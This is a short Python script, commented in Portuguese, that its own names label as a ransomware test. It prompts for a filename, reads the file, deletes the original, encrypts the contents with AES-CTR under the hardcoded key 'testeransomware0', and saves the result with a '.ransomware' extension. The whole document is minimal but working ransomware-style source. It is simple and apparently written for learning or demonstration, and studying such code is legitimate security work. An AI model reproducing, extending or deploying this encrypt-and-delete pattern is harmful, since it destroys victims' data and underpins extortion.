import os
import pyaes

#Abre arquivo a ser cripografado
nome_arquivo = input('Digite o nome do arquivo a ser criptografado (ex: teste.txt): ')
arquivo = open(nome_arquivo, 'rb')
dados_arquivo = arquivo.read()
arquivo.close()

#Remove arquivo original
os.remove(nome_arquivo)

#Chave criptografia
chave = b"testeransomware0"
aes = pyaes.AESModeOfOperationCTR(chave)

#Criptografa arquivo
dados_criptografados = aes.encrypt(dados_arquivo)

#Cria arquivo criptografado
novo_arquivo = nome_arquivo + '.ransomware'
novo_arquivo = open(f'{novo_arquivo}', 'wb')
novo_arquivo.write(dados_criptografados)
novo_arquivo.close()

